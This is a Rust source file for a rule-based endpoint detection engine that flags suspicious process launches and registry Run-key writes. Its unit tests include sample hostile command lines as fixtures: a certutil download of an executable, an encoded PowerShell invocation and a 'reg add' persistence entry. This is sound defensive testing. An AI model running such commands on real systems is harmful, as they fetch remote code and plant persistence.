use crate::tree::{basename, ProcessTree};
use serde::{Deserialize, Serialize};

#[derive(Debug, Deserialize, Clone)]
pub struct Rule {
    pub name: String,
    pub severity: String,
    pub description: String,
  
    #[serde(default)]
    pub event: String,
    #[serde(default)]
    pub image: Vec<String>,
    #[serde(default)]
    pub parent: Vec<String>,
    #[serde(default)]
    pub ancestor: Vec<String>,
    #[serde(default)]
    pub path_contains: Vec<String>,
    #[serde(default)]
    pub cmdline_contains: Vec<String>,
    #[serde(default)]
    pub key_contains: Vec<String>,
    #[serde(default)]
    pub data_contains: Vec<String>,
}

#[derive(Deserialize)]
struct RuleFile {
    #[serde(default)]
    rule: Vec<Rule>,
}

#[derive(Debug, Serialize)]
pub struct Alert {
    pub ts: u64,
    pub rule: String,
    pub severity: String,
    pub description: String,
    pub pid: u32,
    pub ppid: u32,
    pub image: String,
    pub cmdline: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub detail: String, 
    pub chain: Vec<String>,
}

pub struct Engine {
    rules: Vec<Rule>,
}

fn lower(v: &[String]) -> Vec<String> {
    v.iter().map(|s| s.to_lowercase()).collect()
}

fn any_in(list: &[String], text: &str) -> bool {
    list.iter().any(|p| text.contains(p.as_str()))
}

impl Engine {
    pub fn from_toml(text: &str) -> Result<Self, toml::de::Error> {
        let f: RuleFile = toml::from_str(text)?;
        let rules = f
            .rule
            .into_iter()
            .map(|mut r| {
                r.image = lower(&r.image);
                r.parent = lower(&r.parent);
                r.ancestor = lower(&r.ancestor);
                r.path_contains = lower(&r.path_contains);
                r.cmdline_contains = lower(&r.cmdline_contains);
                r.key_contains = lower(&r.key_contains);
                r.data_contains = lower(&r.data_contains);
                r
            })
            .collect();
        Ok(Self { rules })
    }

    pub fn len(&self) -> usize {
        self.rules.len()
    }

    pub fn evaluate(&self, tree: &ProcessTree, pid: u32, ts: u64) -> Vec<Alert> {
        let Some(me) = tree.get(pid) else { return vec![] };
        let name = basename(&me.image);
        let path = me.image.to_lowercase();
        let cmd = me.cmdline.to_lowercase();
        let parent = tree.ancestors(me.ppid);
        let mut out = Vec::new();

        for r in self.rules.iter().filter(|r| r.event != "registry") {
            let ok_image = r.image.is_empty() || r.image.contains(&name);
            let ok_path = r.path_contains.is_empty() || any_in(&r.path_contains, &path);
            let ok_cmd = r.cmdline_contains.is_empty() || any_in(&r.cmdline_contains, &cmd);
            let ok_parent = r.parent.is_empty()
                || parent.first().map_or(false, |p| r.parent.contains(p));
            let ok_anc = r.ancestor.is_empty()
                || parent.iter().any(|p| r.ancestor.contains(p));
            
            let has_cond = !(r.image.is_empty()
                && r.path_contains.is_empty()
                && r.cmdline_contains.is_empty()
                && r.parent.is_empty()
                && r.ancestor.is_empty());

            if has_cond && ok_image && ok_path && ok_cmd && ok_parent && ok_anc {
                let mut chain = vec![name.clone()];
                chain.extend(parent.clone());
                out.push(Alert {
                    ts,
                    rule: r.name.clone(),
                    severity: r.severity.clone(),
                    description: r.description.clone(),
                    pid,
                    ppid: me.ppid,
                    image: me.image.clone(),
                    cmdline: me.cmdline.clone(),
                    detail: String::new(),
                    chain,
                });
            }
        }
        out
    }

    pub fn evaluate_registry(
        &self,
        tree: &ProcessTree,
        pid: u32,
        key: &str,
        value: &str,
        data: &str,
        ts: u64,
    ) -> Vec<Alert> {
        let writer = tree.get(pid);
        let image = writer.map(|p| p.image.clone()).unwrap_or_default();
        let cmdline = writer.map(|p| p.cmdline.clone()).unwrap_or_default();
        let ppid = writer.map(|p| p.ppid).unwrap_or(0);
        let name = basename(&image);
        let key_l = key.to_lowercase();
        let data_l = data.to_lowercase();
        let chain = tree.ancestors(pid);
        let mut out = Vec::new();

        for r in self.rules.iter().filter(|r| r.event == "registry") {
            let ok_image = r.image.is_empty() || r.image.contains(&name);
            let ok_key = r.key_contains.is_empty() || any_in(&r.key_contains, &key_l);
            let ok_data = r.data_contains.is_empty() || any_in(&r.data_contains, &data_l);
            let has_cond = !(r.image.is_empty()
                && r.key_contains.is_empty()
                && r.data_contains.is_empty());

            if has_cond && ok_image && ok_key && ok_data {
                out.push(Alert {
                    ts,
                    rule: r.name.clone(),
                    severity: r.severity.clone(),
                    description: r.description.clone(),
                    pid,
                    ppid,
                    image: image.clone(),
                    cmdline: cmdline.clone(),
                    detail: format!("{key}\\{value} = {data}"),
                    chain: chain.clone(),
                });
            }
        }
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const RULES: &str = include_str!("../rules.toml");

    fn tree_office() -> ProcessTree {
        let mut t = ProcessTree::default();
        t.start(10, 1, r"C:\Windows\explorer.exe".into(), String::new());
        t.start(20, 10, r"C:\Program Files\Office\WINWORD.EXE".into(), String::new());
        t
    }

    #[test]
    fn office_spawning_powershell_alerts() {
        let e = Engine::from_toml(RULES).unwrap();
        let mut t = tree_office();
        t.start(30, 20, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(), "powershell".into());
        let a = e.evaluate(&t, 30, 0);
        assert!(a.iter().any(|x| x.rule == "office-spawns-shell" && x.severity == "HIGH"));
    }

    #[test]
    fn shell_from_explorer_is_quiet() {
        let e = Engine::from_toml(RULES).unwrap();
        let mut t = tree_office();
        t.start(40, 10, r"C:\Windows\System32\cmd.exe".into(), "cmd.exe".into());
        assert!(e.evaluate(&t, 40, 0).is_empty());
    }

    #[test]
    fn temp_path_alerts() {
        let e = Engine::from_toml(RULES).unwrap();
        let mut t = ProcessTree::default();
        t.start(50, 1, r"C:\Users\x\AppData\Local\Temp\evil.exe".into(), String::new());
        let a = e.evaluate(&t, 50, 0);
        assert!(a.iter().any(|x| x.rule == "exec-from-temp"));
    }

    #[test]
    fn empty_rule_matches_nothing() {
        let e = Engine::from_toml("[[rule]]\nname=\"x\"\nseverity=\"LOW\"\ndescription=\"d\"\n").unwrap();
        let mut t = ProcessTree::default();
        t.start(1, 0, "a.exe".into(), String::new());
        assert!(e.evaluate(&t, 1, 0).is_empty());
    }

    #[test]
    fn encoded_powershell_alerts() {
        let e = Engine::from_toml(RULES).unwrap();
        let mut t = ProcessTree::default();
        t.start(60, 1, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
                "powershell.exe -NoP -EncodedCommand SQBFAFgA".into());
        let a = e.evaluate(&t, 60, 0);
        assert!(a.iter().any(|x| x.rule == "powershell-encoded"));
    }

    #[test]
    fn plain_powershell_is_quiet() {
        let e = Engine::from_toml(RULES).unwrap();
        let mut t = ProcessTree::default();
        t.start(61, 1, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
                "powershell.exe -Command Get-Date".into());
        assert!(e.evaluate(&t, 61, 0).is_empty());
    }

    #[test]
    fn certutil_download_alerts() {
        let e = Engine::from_toml(RULES).unwrap();
        let mut t = ProcessTree::default();
        t.start(62, 1, r"C:\Windows\System32\certutil.exe".into(),
                "certutil -urlcache -split -f http://x/a.exe a.exe".into());
        let a = e.evaluate(&t, 62, 0);
        assert!(a.iter().any(|x| x.rule == "certutil-download"));
    }

    

    const RUN_KEY: &str =
        r"\REGISTRY\USER\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run";

    #[test]
    fn run_key_with_temp_target_is_high() {
        let e = Engine::from_toml(RULES).unwrap();
        let mut t = ProcessTree::default();
        t.start(70, 1, r"C:\Windows\System32\reg.exe".into(), String::new());
        let a = e.evaluate_registry(&t, 70, RUN_KEY, "Updater",
                                    r"C:\Users\x\AppData\Local\Temp\u.exe", 0);
        assert!(a.iter().any(|x| x.rule == "registry-run-key"));
        assert!(a.iter().any(|x| x.rule == "registry-run-suspicious-target" && x.severity == "HIGH"));
    }

    #[test]
    fn run_key_with_normal_target_is_only_medium() {
        let e = Engine::from_toml(RULES).unwrap();
        let t = ProcessTree::default();
        let a = e.evaluate_registry(&t, 71, RUN_KEY, "App",
                                    r"C:\Program Files\App\app.exe", 0);
        assert_eq!(a.len(), 1);
        assert_eq!(a[0].rule, "registry-run-key");
    }

    #[test]
    fn unrelated_key_is_quiet() {
        let e = Engine::from_toml(RULES).unwrap();
        let t = ProcessTree::default();
        let a = e.evaluate_registry(&t, 72,
            r"\REGISTRY\USER\S-1\Software\Foo", "x", "y", 0);
        assert!(a.is_empty());
    }

    #[test]
    fn registry_rules_do_not_fire_on_processes() {
        let e = Engine::from_toml(RULES).unwrap();
        let mut t = ProcessTree::default();
        t.start(73, 1, r"C:\Windows\System32\reg.exe".into(),
                r"reg add HKCU\...\Run /v x /d C:\temp\a.exe".into());
        assert!(e.evaluate(&t, 73, 0).is_empty());
    }
}